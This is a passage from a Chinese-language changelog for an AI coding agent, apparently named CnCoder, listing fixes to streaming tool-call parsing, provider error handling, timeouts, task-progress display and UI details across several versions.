  - 修复：在**全部 4 处**独立的工具调用增量累积点加上非空保护 `if !name.is_empty()`（`id` 同理），空串增量不再覆盖有效值。涉及：
    - `cncoder-core/src/agent.rs`（`infer_stream`，CLI/GUI 交互完整循环）——v1.0.75 已修，本版保留；
    - `cncoder-core/src/agent.rs`（另一处流式累积，子代理/批处理路径）——本版修复；
    - `cncoder-cli/src/headless.rs`（`--prompt` 单次执行）——本版修复；
    - `cncoder-cli/src/main.rs`（流式推理辅助路径）——本版修复；
    - `cncoder-cli/src/tui.rs`（流式显示路径）——本版修复。
  - 验证：`target/debug/cncoder.exe --prompt` 在隔离项目复现空名死循环后，修复版再次实测——工具名全部正确解析（`read_file`/`mcp__builtin_filesystem__read_file`/`run_command`/`ask_user`），不再出现"工具未注册/Doom Loop 空工具 ''"，并完整走通"调用 `search_files` 定位 → `read_file` 读取 → 报告文件内容 `hello world from e2e`"的成功链路。
- **新增空工具名断路器（防御纵深）**：`agent.rs` 主循环会对"工具调用全部为空名/空ID 且无正文"的响应计数（`consecutive_empty_tool_runs`）；连续出现时注入一次明确纠正指令，超过 2 次即终止并给出"请切换模型/提供商重试"的可执行提示。即便将来某个提供商/模型原生返回畸形工具调用，也不会再陷入无休止反馈循环耗尽速率/认证配额。仅在异常的"全空工具"响应下触发，正常流不受影响。
- 说明：核心修复位于 GUI/CLI 共用的 `cncoder-core` crate，GUI 下次构建同样生效，不会破坏 GUI（`cncoder-server` 复用 AgentLoop，不自行累积工具调用增量）。

### 备注
- 本版本同时含 CLI 1.0.75（agent 主循环空名覆盖修复）与 1.0.74（SCNet `stream_options` 400 误判修复）。

## [CLI 1.0.75] - 2026-08-26

### 修复
- **SCNet/DeepSeek 流式工具调用被空 name 增量覆盖，导致"模型返回空工具名"死循环、任务卡死**：
  - 现象：v1.0.74 已能移除 `stream_options` 重试成功，但随后持续刷 `WARN 模型返回空工具名（tool_call_id=），跳过执行`，模型反复返回空工具名，agent 反复 push 反馈 → 死循环，直到触发限流/认证失败卡死。
  - 根因：`agent.rs` 流式 tool_call 增量合并处 `if let Some(name) = delta.name { entry.function.name = name; }` ——只要 `name` 是 `Some` 就覆盖，**包括空字符串**。SCNet/DeepSeek 流式返回工具调用时，后续 chunk 的 `name` 字段常为 `Some("")`，把先前已累积的非空 name 覆盖成空，最终工具名为空 → 被"空工具名防护"跳过 → 死循环。`id` 同理。
  - 修复：仅在 `id`/`name` **非空**时才覆盖已累积值（`if !name.is_empty()`），空串增量不再覆盖。与后续合并到 `accumulated_tool_calls` 的既有非空判断保持一致。
  - 说明：本修复位于 GUI/CLI 共用的 `cncoder-core` crate，GUI 下次构建同样生效，不会破坏 GUI。

### 备注
- 本版本同时含 CLI 1.0.74（SCNet 网关 `stream_options` 400 误判修复）、1.0.73（`/model` 容错）、1.0.72（Ecloud/minimax `reasoning` 合并到 thinking）。

## [CLI 1.0.74] - 2026-08-26

### 修复
- **SCNet 等聚合网关的"Authorization格式错误"400 导致 CLI 无法工作的回归（v1.0.71 引入）**：
  - 根因：SCNet 网关对"不支持的请求参数"（如 `stream_options`）返回的 400，其文案恰好是误导性的 `Authorization格式错误，正确格式为Bearer <APIKey>`。v1.0.71 若错误地把所有含 `authorization` 的报错都当成真认证失败**直接上抛、不再移除 `stream_options` 重试**，使得每次协议携带 `stream_options` 的请求（CLI 每次启动首个请求）必然 400 且不恢复 → CLI 显示"认证失败"却其实与 Key 无关（curl 不带该参数发送全部成功）。
  - 修复：`provider.rs` 对 400 一律**先移除 `stream_options` 重试一次**，用重试结果区分两种情形——重试成功即确认是参数性问题并禁用 `stream_options`（后续不再报 400）；重试仍失败才判定为认证/凭证类错误并上抛（供上层切换备用提供商）。两个目标兼得：SCNet 恢复正常可用，真坏的 Key 仍会触发备用模型切换。
  - 说明：本戏修位于 GUI/CLI 共用的 `cncoder-models` crate，GUI 下次构建同样生效。
  - 诊断依据：curl 实测同一 Key 非流式/流式均 `http=200`，`reasoning_content` 正常递增，证明 Key 有效、问题出在 CLI 请求里的 `stream_options`。

### 备注
- 本版本同时含 CLI 1.0.73（`/model` 切换容错）与 1.0.72（Ecloud/minimax `reasoning` 合并到 thinking）的修复。

## [CLI 1.0.73] - 2026-08-26

### 功能
- **`/model` 切换模型容错与更明确提示**：自动剥离模型名前误加的前导短横与空白（如 `/model --minimax-m2.5` 会纠正为 `minimax-m2.5` 并提示"已移除多余符号"），避免模型名拼写笔误导致路由找不到模型、绕到其它提供商后报"Authorization格式错误"的迷惑性失败。同时，当目标模型确实不在任何提供商可用列表中时，明确提示"请用 /models 确认正确名称"。
- 说明：`Authorization格式错误`（HTTP 400）对 mimo 等网关通常是对**非法模型名**的误报响应，而非 Key 失效；已用 curl 实测确认 mimo 与 Ecloud 的 Key 均有效，仅 SCNet Key 需要更换。

### 备注
- 本版本同时含 **CLI 1.0.72** 的修复：Ecloud/minimax 的 `reasoning` 推理字段经 serde alias 并入 `reasoning_content` 并合并到 thinking，长推理阶段在 CLI/GUI 实时可见，不再"无输出假卡死"（位于 GUI/CLI 共用的 `cncoder-models` crate）。

## [CLI 1.0.72] - 2026-08-26

### 修复
- **彻底修复切换到 Ecloud / minimax-m2.5 模型后长时间无任何输出**：
  - 根因：Ecloud 聚合平台流式返回的推理内容放在 `delta.reasoning` 字段（与 DeepSeek 的 `reasoning_content` 字段名不同），而解析器只认 `reasoning_content`，导致 `reasoning` 被 serde 静默丢弃。模型处理复杂 agent 任务时会先进行很长一段推理，期间 `delta.content` 为空，CLI 因看不到思考过程而长时间一片空白，用户误以为程序卡死（只得 Ctrl+C）。
  - 修复：`types.rs` 的 `DeltaMessage` / `ChatMessage` 的 `reasoning_content` 字段增加 `#[serde(alias = "reasoning")]`，使 Ecloud 的 `reasoning` 反序列化时并入 `reasoning_content`；`provider.rs` 流式解析把 `reasoning_content`（含 Ecloud 的 reasoning）合并进 `thinking` 增量，CLI/GUI 的思考区域随之实时显示推理过程，不再出现长空白。
  - 已验证：curl 实测 Ecloud (`zhenze-huhehaote.cmecloud.cn/api/coding/v1`) 流式返回确认 `delta.reasoning` 承载推理、`delta.content` 承载正文，修复后两者均能正确解析与展示。
  - 备注：本修复位于 GUI/CLI 共用的 `cncoder-models` crate，GUI 下次构建发行版同样生效。

## [CLI 1.0.71] - 2026-08-26

### 修复
- **修复提供商 API Key 无效/过期导致 CLI 完全无法工作**：
  - `provider.rs`：认证/凭证类错误（如 SCNet 返回 `Authorization格式错误`）此前被误判为 `stream_options` 不支持而触发降级，既掩盖了真实的认证失败，还会永久禁用 `stream_options`（丢失 usage 信息）。现改为：认证类错误不会误禁用 `stream_options`，并保留原始错误上抛。
  - `agent.rs`：新增 `is_auth_error` 判定，认证失败时不再重试同一盏坏 Key（重试无意义），而是直接切换到备用模型（`simple ↔ complex`，往往落在另一提供商，如 mimo/Ecloud）。任务因单个提供商死 Key 卡住的问题得以解决。
- 备注：本修复位于 GUI/CLI 共用的 `cncoder-core` / `cncoder-models` crate，GUI 下次构建发行版同样生效。

## [CLI 1.0.70] - 2026-08-26

### 修复
- **修复 CLI 探索项目时被工具冷却卡死（"根本无法工作"）**：只读工具（`read_file` / `grep_search` / `list_directory` / `glob` / `search_content` 等 Low 风险工具）失败多为"文件不存在"等探索性结果，属于模型在陌生项目里正常试错。此前连续失败 3 次即触发 60 秒冷却，模型反复调用同一工具时被持续拦截，导致 CLI 完全无法推进任务。现改为：**只读工具失败不触发冷却、也不计入连续失败上限**（`agent.rs` 新增 `is_readonly_tool` 判断，MCP 工具因标记为 High 风险不受此豁免）；非只读工具（写文件、执行命令等）仍保留原有冷却与失败上限保护。
- **增强 `read_file` "文件不存在"错误提示**：引导模型先用 `list_directory` / `glob` 查看项目实际目录结构再读取真实文件，避免模型臆造路径反复失败。

## [CLI 1.0.69] - 2026-08-25

### 改进
- **所有给用户的模型示例全部改为国产模型**：`/model` 用法、`--model` 帮助、`config set default_model` 示例中的 `gpt-4o` / `claude-sonnet-4-20250514` 等国外模型全部替换为国产可用模型（`deepseek-v4-flash` / `minimax-m2.5` / `qwen3.7-max`），确保界面不再引导用户使用国外不可用的大模型。

## [CLI 1.0.68] - 2026-08-25

### 改进
- **精简启动告警噪音**：默认日志不再输出两类 WARN——
  - `从配置文件获取 XXX 的 API Key（建议改用环境变量，更安全）`（SCNet / mimo / Ecloud 等每次启动刷屏）→ 降为 `debug`；
  - `AI 自动选择最终回退: 复杂度=…, 使用默认提供商…（原请求: …）` → 降为 `debug`。
  「当前使用的模型」仍由 info 级 `模型路由: 复杂度/提供商/模型` 与 Agent 的 `[路由] 提供商/模型` 正常展示；相关信息在 DEBUG 级别依旧可查，不影响排查。

## [CLI 1.0.67] - 2026-08-25

### 改进
- **`stream_options` 支持状态缓存**（`cncoder-models`）：SCNet 等聚合平台不兼容 OpenAI 流式的 `stream_options: {include_usage:true}` 参数，每次流式请求都会先返回一次 HTTP 400（网关还误报为"Authorization 格式错误"），代码再移除该参数重试成功——功能不失败但每次请求都多一次 400 往返、拖慢响应并刷屏告警。现为 `OpenAiProvider` 增加 `stream_options_ok` 状态缓存：一旦某 provider 因 400 移除该参数重试成功，后续流式请求直接不再携带 `stream_options`，彻底消除多余的 400 往返。
- **CLI 交互界面美化**：启动欢迎横幅改为居中、上下边框的彩色样式（终端下显示青/黄/灰彩色，管道/重定向时自动退化为纯文本，不外泄转义序列），并新增品牌副标语。为避免终端字体下中英文框线宽度不一致导致的左右边框对不齐，仅保留上下边框、去掉左右竖线。交互模式信息块同步美化：模型名高亮、帮助/退出口令改为可读的提示式展示。
- **删除国外不可用默认模型 gpt-5.4**：`--model` 默认值由 `gpt-5.4` 改为空（自动模式），并统一了 headless 与交互模式的模型解析逻辑——此前交互模式因比较哨兵写死为 `gpt-4o`、与默认值 `gpt-5.4` 不匹配，导致不传 `--model` 时横幅错显示 `gpt-5.4`。现在不传 `--model` 时自动回退到配置默认提供商的默认模型（如 `DeepSeek-V4-Flash-0731-Event`），不再出现任何 gpt-5.4 字样；显式 `--model X` 仍优先生效。

## [1.0.150] - 2026-08-26

### 移除
- **彻底删除内置 `builtin_filesystem` MCP 服务器**（`cncoder-tools` 同 CLI 1.0.83）。其 5 个文件工具（read_file/list_directory/search_files/get_file_info/read_file_lines）与原生工具 100% 重复且参数命名不一，是"传错参数名"等误调用的混淆根源。删除后模型仅面对唯一一套文件工具与参数名，工具列表更精简。
- 清理：`BUILTIN_SERVERS`/`get_builtin_tools`/`execute_builtin_tool` 分支、执行器与辅助函数及绑定测试全部删除；设置页移除 filesystem 描述分支（现内嵌 3 个内置服务器：Memory/GitHub/SQLite）。
- 验证：`cargo check --workspace` 通过，`cncoder-tools` 756 项测试全通过。

## [1.0.149] - 2026-08-26

### 修复
- **`read_file_lines` 首次调用即用对参数**：此前模型常误传 `start`/`end`（工具要求 `start_line`/`end_line`），执行端零容忍直接报错，模型改参数再调一次。现执行端兼容别名 `start`/`end` 并同时接受 JSON number 与数字字符串（`cncoder-tools`，与 CLI 1.0.82 同一修复），schema 描述也明确"参数名必须是 start_line，不要写成 start"。首次调用即成功，不再浪费一轮往返。
- 回归保护：新增 `test_read_file_lines_accepts_start_end_alias_and_strings`。

## [1.0.148] - 2026-08-26

### 修复
- **Goal Gate 不再把"向用户提问/征求方案"误判为"任务未完成"而注入续写提示**：模型排查完后以"你希望用哪种方案修复？我推荐**方案一…**"向用户征求意见时，本应停下来等用户在方案间选择或输入自己的方案，此前却被当成未完成连续注入续写提示（聊天里出现 `[Goal Gate] 任务可能未完成，注入续写提示（第 1/12 次）`）。根因是提问识别只认"以 ? 结尾"或固定关键词，忽略了"句中问号+建议收尾"的形态。现新增规则 6b：已调用工具、内容合理长度内且任意位置含问号即放行为"等待用户输入"。与 `cncoder-core` CLI 1.0.81 同一修复。
- 回归保护：新增 `test_goal_gate_awaits_user_choice_midtext_question`，既有 Goal Gate 测试 12/12 通过。

## [1.0.147] - 2026-08-26

### 修复
- **修复"问它当前用什么模型，却答 Claude 3.5 Sonnet"的虚构身份问题**：系统提示现在会注入**当前实际使用的模型名**（与 `cncoder-core` CLI 1.0.80 同一修复，构建 Prompt 时用 `router.route()` 解析真实模型、无路由器时回落到默认模型名），并明确指令模型"当被问及当前模型时如实回答、不要虚构身份"。此前系统提示从不包含模型名，模型面对"当前用的什么模型 / 你是什么模型"只能凭训练记忆臆造，与实际路由的模型（如 minimax）不符。
- 回归保护：`cncoder-core` 新增 `test_build_prompt_injects_current_model_name`（断言系统提示含 `[[当前模型]]` 标记与真实模型名），测试通过。

## [1.0.146] - 2026-08-26

### 修复
- **修复 GUI「工具调不动」——模型反复调用工具但全被丢弃（"丢弃完全无效的 tool_call…处理了 3 个 → 保留 0 个"）**：
  - **真正的根因**：不是新的逻辑缺陷，而是 **GUI 二进制跑的是旧版内核（2026-08-25 构建），缺少 2026-08-26 当天在 `cncoder-core` 合入的「流式工具调用空名/空ID 覆盖」修复**（commit `e884b70`，CLI 1.0.76 同源）。CLI 已拿到该修复，GUI 因久未重建仍用旧代码。
  - **根因机制**（拿真实 SCNet 流实测复现）：SCNet/DeepSeek 流式工具调用中，**第 1 个 delta 块带有效 `id` 与 `function.name`**（如 `"id":"call_9895..."`,`"name":"list_files"`），但**后续块只续传 `arguments`，而 `id`/`name` 是空字符串**（非 null）。旧内核的累积逻辑直接用空串把前面已累积的有效 `id`/`name` **覆盖成空**，导致所有 tool_call 变成「id 和 name 均为空」→ 被容错逻辑判定为「完全无效」全部丢弃 → 模型只能改用文字描述操作 → 触发自动续写，不断死循环。当前内核的非空保护（`if !id.is_empty()` / `if !name.is_empty()`）已避免覆盖，累积出的工具调用完整有效。
  - **验证**：用 `curl` 直连 SCNet 抓到的真实流块（块1 带 id/name、块2/3 空 id/name）新增回归测试 `test_scnet_tool_call_empty_continuation_preserves_id_name`，断言解析+非空保护累积后 `id=call_9895...`、`name=list_files`、`arguments` 完整。测试通过。
- 基于当前 `cncoder-core` 内核重新构建 GUI（一次性带上今天 1.0.76~1.0.79 针对 SCNet/Ecloud 的流式解析、空工具名断路器、思考显示、429 回退等所有共享修复）。

## [1.0.145] - 2026-08-25

### 修复
- **「大模型一直思考中、整个 CnCoder 停止响应」的根因修复**：实测复现为大模型陷入「思考 → 变换参数工具调用 → 再思考」的跨流死循环时，每个流都很短、工具签名每次都在变，导致此前所有 180 秒级的防御全部失效——
  - 单流 `thinking_only_timeout_secs` 只在**单次流式推理内**生效，每个流很快以工具调用结束，不触发；
  - 会话级 `no_content_timeout_secs` 计时器在**每次迭代开始**和**工具签名变化**时都会被重置，变成只度量单次迭代内的时长，`last_content_instant` 永远不足 180s，从不触发；
  - `max_consecutive_no_content_iterations` 依赖「相同工具 / 无工具」签名，换参数循环会每次重置计数，也不触发。
  结果整个任务只能硬等到 **`agent_timeout_secs`（1800 秒 / 30 分钟）总超时**才被中断，期间前端没有新输出、停止按钮也难以救场，用户只能强杀进程。
- **新增 run 级「面向用户正文」跨迭代墙钟**（`no_content_wall_clock_timeout_secs`，默认 600 秒 / 10 分钟）：只在下一次**真正输出正文 Token** 时才重置，迭代边界与工具签名变化**都不会**重置它。一旦超过阈值，先尝试**自动切换备用模型**继续（`try_model_recovery`）；无备用模型可切换时直接止损，发送明确的 Warning + Error 让前端恢复可用。把「卡死黑洞」从等 30 分钟兜底提前到最快 10 分钟自动处理，且可在设置 → Agent 行为中配置（0=禁用，最大 3600s）。

## [1.0.144] - 2026-08-25

### 修复
- **任务进度条不显示的根因修复**：此前任务进度条只识别模型输出的 `[task-step]...[/task-step]`（方括号成对）标记。而「国产模型」实际常把 `<task-step>` 当成 markdown 列表项前缀连用、以开标签作分隔、不写闭标签（如 `<task-step>步骤A <task-step>步骤B`），这类输出后端解析器完全不识别，导致 `task_steps` 事件从未发出、**任务进度条一直不出现**。现已增强后端 `parse_task_step_markers`，兼容三种风格：成对方括号、成对尖括号（XML）、以及**无闭标签的尖括号分隔风格**（末尾步骤也正确提取；方括号未闭合仍按流式截断忽略，避免半截垃圾步骤）。实测用户场景的 `<task-step>分析数据库所有表字段 <task-step>生成… <task-step>… 测试验证所有页面` 可以正确解析出全部步骤并驱动进度条。
- **聊天正文不再显示原始 `<task-step>` 标记**：修复前的这些标记会以原始文本形式泄露到聊天正文（如"`<task-step>分析… <task-step>生成…`"）。现前端 `preprocessMarkdown` 在渲染前统一剥离 task-step 系列标记（含 `<task-step>`/`</task-step>`/`[task-step]`/`[/task-step]`/`[task-current N]`），聊天内容更干净。

## [1.0.143] - 2026-08-25

### 改进
- **MCP 工具调用超时提升到 120 秒并可配置（原固定 60 秒）**：MCP 工具（如 Playwright 的 `browser_navigate`/`browser_snapshot`）在导航加载较慢页面时经常超过 60 秒而被误判为超时，触发服务器重启、调用失败，前端还易出现永久"运行中"。现将 MCP 调用超时由固定的 60 秒提升到 **默认 120 秒**，并通过 `ToolContext.tool_timeouts` 支持按 `mcp_timeout_secs` / `mcp` / 具体工具名三个键覆盖；同时对 MCP 客户端「获取调用锁」与「慢路径锁匹配」增加显式超时（默认 120s / 5s），避免服务器忙锁等待导致调用无限挂起。
- **工具调用卡片的「永久运行中」兜底**：此前工具卡片的 running → success/error 状态完全依赖后端 `tool_call_finished` 事件，一旦事件丢失或执行挂起，卡片会永久显示"运行中"（实测可停留半小时）。现在前端为每个进入 running 状态的工具卡片记录启动时间戳，并每 10 秒巡检一次，对运行超过 **150 秒** 的 running 卡片自动标记为 `interrupted`（任务即使已结束也照样清理），杜绝"运行中"卡死不退。

### 修复
- **`edit_file` 大小写不同导致的偶发失败**：模型提供的 `old_str` 与文件实际内容在大小写上不一致时（如 `adminPower` vs `adminpower`），精确匹配失败且原有模糊匹配不处理大小写，导致编辑失败。现 `edit_file` 的模糊匹配**大小写不敏感**（ASCII 统一小写后再比较），同时保留缩进无关匹配与 CRLF 行尾归一（`lines()` 自动去掉 `\r`），`map_fuzzy_pos_to_original` 位置映射同步改为 `eq_ignore_ascii_case`，提高这类编辑的成功率。
- **`edit_file` 匹配失败的错误提示过于笼统**：找不到目标内容时仅打印文件前 10 行，模型难以定位原因。现错误信息补充可操作建议：提示"目标文件路径可能不对（模型有时会选错相似文件，如 Models/ 与 Controllers/ 下同名类）"、可用 `start_line` 缩小范围或改用 `write_file` 整文件重写。

## [1.0.142] - 2026-08-25

### 改进
- **流式响应空闲超时可配置**：此前流式推理空闲超时（两个 chunk 之间的最大间隔）与思考超时（模型连续仅输出思考/工具调用）均为固定 60 秒，长任务中模型长时间思考/调用工具时会被误判为"空闲"而中断。现将默认值提升到 **180 秒**，并在 **设置 → Agent 行为** 页新增两个可配置项「流式响应空闲超时（秒）」与「思考超时（秒）」（0=禁用，最大 600 秒），保存后立即生效，无需重启。

## [1.0.141] - 2026-08-25

### 改进
- **任务完成总结的文件变动列表过多时占满聊天窗口**：此前全部文件变动一次性内联列出，文件多时（几十个）会把整个聊天窗口撑满。现内联列表最多只显示**最近修改的 3 个文件**（后端 `session_changes` 新增 `last_modified` 时间戳并按最近修改倒序返回），并在列表下方提示"仅显示最近 3 个文件"；统计区"共 XX 个文件"在文件数超过 3 时变为链接，点击弹出**全量文件变动模态框**（500×800px、内容区自动滚动），可查看全部文件的 diff 详情、单独还原或全部接受/还原。

## [1.0.140] - 2026-08-24

### 改进
- **任务完成总结的「任务完成」标题样式化**：在任务总结正文起始处（分隔线之后）统一渲染「任务完成」标题，使用强调色并采用恰当的字号（较此前更大、但仍收敛，非超大标题）；同时剥离模型在总结正文自带的开头的「任务完成」标题行，避免重复显示。
- **Ctx 占用率占比过小被误显示为 0%**：状态栏 Ctx 原用 `Math.round(占用率*100)` 取整，会话仅几轮、Token 占比 <0.5% 时取整为 0%，给用户“未实现或异常”的错觉。改为保留一位小数（如 `0.2%`、`1.5%`），并去掉整数的 `.0`（`12%` 而非 `12.0%`）。
- **文件编辑器部分语言高亮缺失、PHP 全白字**：`detectLanguage` 的语言映射缺少 php 等条目，`.php` 文件被降级为 `plaintext`，Monaco 当成纯文本显示全白。现补全 php、c/cpp/csharp、ruby、lua、perl、kotlin、swift、less、ini/cfg/conf、dockerfile 等常用语言映射（`.c/.h` 映射到 `cpp`，Monaco 无单独 c contribution；支持 `.blade.php`、`Dockerfile` 特判），这些语言文件恢复语法着色。

### 修复
- **任务执行中多次调用 `todo_write` 工具，聊天框最下一行始终不出现任务进度框/任务列表**：根因是 `todo_write` → `task_steps` 的同步逻辑（`sync_task_steps_from_todo_write`）此前仅接线在 `run_single`（headless/批量/子代理路径），而 GUI 主路径走 `run` → `step_execute`，工具执行成功后从未调用该同步，导致 `task_steps` 事件从未发送、前端进度条数据源始终为空。现已在 `step_execute` 的串行与并发两条工具执行路径补上同步（与 `run_single` 一致），并新增回归测试 `test_run_todo_write_emits_task_steps_event` 验证 GUI 主路径下模型调用 `todo_write` 会发送 `TaskSteps` 事件。
- **编译警告清理**：修复 5 类 Rust 编译警告。① `agent.rs` 会话级无正文超时计时器 `last_content_instant` 存在 4 处冗余赋值（初始化值及 continue/循环边界前的重置从未被读取），删除冗余赋值、将声明移入主循环；② `lib.rs` 的 `build_provider_config` 未使用的 `provider_name` 参数已删除（同步修改 4 处调用点）；③ 从未被调用的 `is_builtin_provider` 函数已删除（其设计意图与实际逻辑矛盾——内置提供商的 `available_models` 为空、依赖 `custom_models` 填充，实现该判断会导致模型列表被清空）；④ `git_is_repo`/`git_init` 两个 Tauri 命令此前**未注册到 `invoke_handler`**，前端 Git 面板调用会失败（真实 bug），现已注册。
- **本轮新增的文件被统计为「修改」**：新建文件在工具写盘与基线快照之间存在竞态，基线检查点可能捕获到"文件已存在"，导致 diff 被误判为 `Modified`。现在 `record_session_change` 在记录变更时（写盘前的钩子里）判断目标文件是否已存在于磁盘，若不存在即标记该文件为「本轮新增」（`was_new`），后端统计与前端展示一律计为 `Added`；即使新增文件本轮后续又被多次修改/覆盖，仍正确计为新增。
- **文件区接受/还原文件后，聊天框文件变动列表未同步**：根因是路径格式不一致——后端 `record_session_change` 记录的是「相对 project_root + 正斜杠」路径（如 `src/foo.php`），而文件树/编辑器传入的是**绝对路径**（如 `E:\project\src\foo.php`），导致 `accept_session_file`/`revert_session_file` 用绝对路径去 map 里 `remove`/`find` 时匹配不到记录：接受后记录未移除、聊天卡片刷新后列表不变；还原时甚至直接报「文件不在变更记录中」。现新增 `normalize_session_change_path` 将前端传入路径统一规范化为相对 project_root 的正斜杠路径后再匹配/移除，并在 `remove_session_change` 内做规范化匹配双保险；广播事件仍使用原始路径以匹配前端 `tab.path`。
- **设置-模型设置中「已配置提供商」列表的编辑按钮图标错误**：编辑按钮 `title="编辑"` 却使用了 `FiRefreshCw`（刷新）图标，已改为 `FiEdit`（编辑）图标。
- **APP 关闭再打开后，未接受/未拒绝的文件变动消失**：会话文件变更记录（`session_changes`）此前是纯内存结构，重启即清空。现持久化到项目检查点目录下的 `session_changes.json`，每次记录/移除/清空同步写盘，`CheckpointCallbackWrapper` 启动时自动恢复上次会话的未决变更，重启后继续显示并可继续接受/还原。
- **文件区已打开的文件，APP 关闭再打开后丢失标签**：编辑器打开的标签仅存于内存。现将打开的标签（路径/名称/语言/固定标记）与活动标签持久化到 `localStorage`，启动后自动重新打开上次的标签并从磁盘加载内容。

## [1.0.139] - 2026-08-24

### 修复
- **会话历史压缩后，LLM 声称「I've lost context from the compressed history」、上下文保真度不足**。经排查，压缩前生成会话精要的机制（LLM 语义压缩 `compact_with_llm` + 规则结构化摘要 `<compaction>` + 多层级 `session_summary` + checkpoint 记忆）已存在且触发链完整，但存在 4 处缺陷导致其"没正常工作"，本次全部修复：
  - **最后几次对话只保留 4 条而非「几轮完整对话」**：`compact`/`compact_with_llm`/`auto_compact` 三处硬编码 `keep_recent=4`，与压缩预算配置 `keep_recent_count: 20` 不一致，多工具长轮次往往不足一轮完整对话。改为统一从 `TokenBudget.keep_recent_count` 读取，压缩后保住最近 N 条完整对话（默认 20）。
  - **压缩后缺少「已压缩历史 / 最近原始对话」边界提示**：摘要与最近消息直接拼接，LLM 可能把最近原始消息误当新问题而重复询问。三处压缩路径统一在摘要系统消息上标注边界说明，引导 LLM 结合两者继续、勿重复询问。
  - **规则摘要对中文叙述保真度差**：`generate_summary` 原按「动词开头 / `- `列表」逐行匹配，中文大模型常用"先…再…因此…"连句而漏判，整段被截断成 200 字符丢失推理链。新增 `split_sentences` 按中文/英文句读切分，未命中动词的叙述碎片进入新增 `narratives` 字段并渲染为 `<context>` 块。
  - **LLM 压缩降级无诊断**：`compact_with_llm` 失败降级后仍返回成功，agent 一律误报「LLM 压缩成功」。改为返回 `CoreResult<bool>`，区分真正 LLM 语义摘要 / 内部降级规则压缩 / 调用错误，agent 层分别记 `info`/`warn` 日志，便于确认压缩路径。
- 同步调整受影响的压缩单元测试并新增 4 条：配置值生效、边界提示、中文叙述切分、`<context>` 渲染。

## [1.0.138] - 2026-08-24

### 修复
- **任务总结中有序列表最后一项间歇性「不被识别、黏在上一项内容里」**：表现为总结里 `4. 点击"清除"可移除已上传的图片5.提交表单后图片路径保存到数据库`——前 4 项序号正常显示为列表项，第 5 项"5.提交表单后…"没被识别为新列表项，并到第 4 项内容后。根因：LLM **流式输出**时把第 5 项并进上一项行尾且点号后不打空格（`图片5.提交`），而前端已有的「中文后紧跟编号→补换行」自愈正则以「数字. +空格」为前提（覆盖 `功能5. 测试验证` 形态），对点后无空格的 `图片5.提交` 不生效，于是这个流式小瑕疵被固化渲染。后端最终完整输出（入库历史/`InferenceComplete`）是规范格式，故重开软件又恢复正常。现增强 `preprocessMarkdown`：新增「点号后**直接跟中文**→ 补换行并补空格」规则，并加防误伤保护——`价格1.5元`（点后跟数字）、`版本2.0发布`（数字）、`图5.A所示`（字母）均不被误断。修复在渲染层，历史加载/重开路径同步受益

## [1.0.137] - 2026-08-23

### 修复
- **任务正常完成时实时看不到总结（重开软件才可见）**：任务结束前界面不输出任何总结内容，关闭再打开软件后完整总结才出现。根因是前端竞态——后端把总结通过 `Token` 事件流式发送，前端累积在 `streamingAssistant`；但 `done`/`error` 终止事件到达时 `useAgent` 立即复位 `isRunning`，而终止事件本身经 rAF 延迟到下一帧才被 `appendEvents` 处理，期间 ChatPanel 的清理 effect 看到 `isRunning=false` 直接把 `streamingAssistant` 置空，尚未冲刷进消息列表的总结被丢弃。现修复：
  - `useAgent`：`done`/`error` 事件改为**同步冲刷** pending 事件后再复位 `isRunning`，确保终止事件在 `streamingAssistant` 被清理前被处理，总结完整写入消息列表
  - `ChatPanel`：清理 effect 不再直接丢弃残留流式内容，而是冲刷为正式消息，兜底异常终止/超时等无终止事件的场景
- **流式响应空闲超时（60 秒无数据）过于苛刻**：`stream_idle_timeout_secs`（流式推理 idle 超时）与 `thinking_only_timeout_secs`（纯思考超时）默认值由 60 秒提升到 180 秒，避免模型思考/工具执行较长时被误判为连接中断而反复重试
- **`cncoder-plugins` 空目录测试在装有全局插件的机器上失败**：`load_all` 会合并 `~/.cncoder/plugins` 下的全局插件，测试假设空环境导致 `test_load_empty_dir` 断言 `skills.is_empty()` 失败。现 `PluginCompatLayer` 支持指定 home 目录（测试隔离用），相关 `load_all` 测试改用临时 home，不再受真实用户目录影响

## [1.0.136] - 2026-08-23

### 修复
- **模型回复正文混入 `undefined`/`${...}` 等 JS 泄漏值**：mimo 等国产模型在拼接工具结果/模板时，把 JS 运行时语义值 `undefined`、`null`、`NaN`、`[object Object]` 或未求值的 `${...}` 占位符直接打进正文（如「SSH 执行：undefined」），既污染展示又让 Goal Gate 在残次正文上误判。现后端与前端同步添加**代码围栏感知**的泄漏剥离（只清围栏外正文，围栏内合法代码如 `const x = undefined;` 保留）：检测到泄漏即注入定向恢复让模型重新生成，写入历史前也统一清洗，重开旧会话不再复现。围栏检测按三反引号分隔符切分，规避围栏内内联反引号（如 `` `${name}` ``）导致的误删
- **模型在等用户反馈时任务却"反复续写后异常结尾"**：执行类任务中模型排查完成、停在「请检查以上配置后告诉我具体是哪个链接404，我帮你排查」等用户回答时，Goal Gate 未识别该「等待用户输入」场景，误判未完成并反复注入 `任务可能未完成`，最终超限突兀收尾。现规则 6/7.7 补充：模型已调用过工具后向用户澄清/索要必要信息（含「告诉我/请提供/请你确认」等信号、符合问句或短句），视为正常停点放行，把问题呈现给用户

## [1.0.135] - 2026-08-23

### 改进
- **发送快捷键与主流 AI Coding 工具一致**：输入框内按 `Enter` 直接发送消息，`Shift+Enter` 换行（原先需 `Ctrl/Cmd+Enter` 发送、`Enter` 换行）
- **Toast 提示分类配色**：统一为深底 + 白字的三类语义色——成功（深绿）、信息（深黄）、错误（深红），暗色主题下更清晰，避免浅色背景误导为错误
- **麦克风权限提示优化**：语音输入缺少麦克风权限时，由「红色错误提示」改为「深黄信息提示」，文案补充具体授权操作指引（点击浏览器地址栏麦克风图标改权限后重试），显示时长延长 50%（4500ms）
- **移除输入框下的「从后端刷新会话消息」按钮**：界面更简洁，会话消息随对话历史下拉与切换自然刷新

### 新增
- **会话标签（D1/D2 等）右键菜单导出**：在聊天窗口顶部的会话标签上右键，可选择将当前会话导出为 **HTML** 或 **Markdown** 文件，自包含页面含消息、思考过程、工具调用等分段样式

## [1.0.134] - 2026-08-23

### 修复
- **打开软件时 Ctx 恒为 0% 不合理**：Ctx 占用此前只在每次推理完成后由模型 API 返回的 `prompt_tokens` 更新，打开软件尚未推理时保持初始 0%，即使加载了有内容的历史会话也不显示占用。现 `get_session` 返回会话已有消息的估算 Token 数（正文 + 工具调用参数/结果 + 推理内容），打开软件加载到上次会话后，前端据此初始化 Ctx 进度（消息 token / 上下文容量 300K），首次真实推理后仍由 API 真实 `prompt_tokens` 覆盖

### 改进
